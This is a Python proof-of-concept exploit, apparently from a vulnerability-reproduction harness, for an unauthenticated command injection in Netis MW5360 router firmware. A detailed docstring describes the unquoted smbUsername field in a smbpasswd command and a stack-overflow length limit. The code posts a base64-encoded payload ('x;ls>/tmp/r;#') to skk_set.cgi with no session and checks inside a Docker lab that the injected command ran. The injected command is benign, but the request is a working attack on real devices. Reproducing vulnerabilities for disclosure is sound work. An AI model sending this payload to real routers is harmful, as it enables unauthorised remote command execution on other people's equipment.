#!/usr/bin/env python3
"""VULN-mw5360-82 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field smbUsername, executed by cscripts samba.sh (CWE-78).

Vendor /bin/script/*.sh are symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  The skk_set action `smb_set` writes the samba
MIB fields and then runs /bin/script/samba.sh (libapmib.so string table
".../bin/script/samba.sh...").  Invoked as samba.sh, call_samba (0x41de68)
reads the MIB:

    apmib_get(0x1c8, smbEnabled)   ; 0x41dee0
    apmib_get(0x1c9, smbAccount)   ; 0x41def4
    apmib_get(0x1ca, smbUsername)  ; 0x41dff0 (32-byte string field)
    apmib_get(0x1cb, smbPassword)  ; 0x41e004
    createSambaAccount(username, password)  ; 0x41dd20

createSambaAccount builds (line 0x158):

    echo -ne '%s\n%s' | smbpasswd -a -s %s 2>/dev/null   ; 0x41de48

with the first two %s = password (inside single quotes) and the last %s =
smbUsername UNQUOTED.  A username containing `;` therefore terminates the
smbpasswd command and runs arbitrary shell commands through RunSystemCmd's
/bin/sh -- CWE-78.

Field size note: the function first sprintf()s the username into a 0x28-byte
stack buffer (0x41dde0: "%s::0:0:%s:/:/bin/sh"), so a username longer than
~13 bytes overwrites the saved $ra / the argument pointers before the command
is reached (qemu then reports signal 11 after executing the command).  The
PoC uses the 13-byte payload  x;ls>/tmp/r;#  which keeps the argument
pointers intact: the injected `ls > /tmp/r` runs first, and the process only
crashes afterwards on return.

Setter: unauthenticated POST /cgi-bin/skk_set.cgi with
smb_set=1&smbEnabled=1&smbAccount=1&smbUsername=base64(payload)  (the field is
type 0x10 -> base64 decoded by loop_set), no Cookie; skk_get routerState
returns "login_flag":"0".

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/samba.sh cannot be
executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt magic
requires 0), so the RunSystemCmd("/bin/script/samba.sh") triggered by smb_set
fails with exec-format errors.  The PoC therefore invokes the very same vendor
script directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 12 \
        /qemu-mipsel-static /bin/script/samba.sh

Checks (all must hold for PASS):
  1. baseline: marker file does not exist yet;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign smbUsername=smbuser -> ["SUCCESS"], samba.sh -> no marker;
  4. control: payload stored via skk_set but samba.sh not run -> no marker;
  4b. skk_get reflects smbUsername == base64(payload) (field really is oid 0x1ca);
  5. trigger: samba.sh runs -> marker holds the ls listing (contains "etc" and "web").
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r"
SCRIPT = "/bin/script/samba.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload():
    """13-byte payload: break out of `smbpasswd -a -s %s`, run ls, keep ra intact."""
    return "x;ls>" + MARKER + ";#"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_samba(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "12",
                            QEMU, SCRIPT], capture_output=True, timeout=60)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def post_smb(base, username):
    body = urllib.parse.urlencode({"smb_set": "1", "smbEnabled": "1", "smbAccount": "1",
                                   "smbUsername": base64.b64encode(username.encode()).decode()}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: marker must not exist yet
    out = read_marker(container)
    checks.add("baseline: %s does not exist yet" % MARKER,
               out == "", "marker content len=%d" % len(out))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign username -> SUCCESS, samba.sh -> no marker
    st, body = post_smb(base, "smbuser")
    rc, sout = run_samba(container)
    out = read_marker(container)
    checks.add("control: benign smbUsername=smbuser -> SUCCESS, samba.sh writes no marker",
               st == 200 and "SUCCESS" in body and out == "",
               "HTTP %d body=%r marker_len=%d" % (st, body.strip()[:40], len(out)))

    # 4) control: payload stored but samba.sh not run yet
    pl = payload()
    if len(pl) >= 32:
        print("[FAIL] payload too long for the 32-byte smbUsername field: %d" % len(pl))
        finish("FAIL", "payload too long: %d >= 32" % len(pl))
    st, body = post_smb(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but samba.sh not run -> no marker",
               st == 200 and "SUCCESS" in body and out == "",
               "HTTP %d body=%r marker_len=%d" % (st, body.strip()[:40], len(out)))

    # 4b) skk_get reflects smbUsername == base64(payload)
    b64pl = base64.b64encode(pl.encode()).decode()
    st, body = http_request(base + "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0")
    checks.add("smbUsername in MIB equals base64(payload) (skk_get)",
               ('"smbUsername":"' + b64pl + '"') in body,
               "HTTP %d b64=%s" % (st, b64pl))

    # 5) trigger: run samba.sh -> createSambaAccount -> echo -ne '..' | smbpasswd -a -s x;ls>/tmp/r;#
    rc, sout = run_samba(container)
    out = read_marker(container)
    print("samba.sh output tail: %r" % sout[-240:])
    lines = [x for x in out.splitlines() if x.strip()]
    ok_listing = ("etc" in lines and "web" in lines)
    checks.add("trigger: samba.sh ran the injected ls -> marker holds the listing",
               ok_listing, "marker lines=%r" % (lines[:6],))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s smb_set=1&smbEnabled=1&smbAccount=1&smbUsername=base64('x;ls>/tmp/r;#') wrote MIB oid 0x1ca; "
          "cscripts samba.sh call_samba -> createSambaAccount 0x41dd20 built 'echo -ne ... | smbpasswd -a -s %%s' with the "
          "username unquoted and ran ls>/tmp/r; benign and no-trigger controls wrote no marker; login_flag=0" % SET_PATH)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
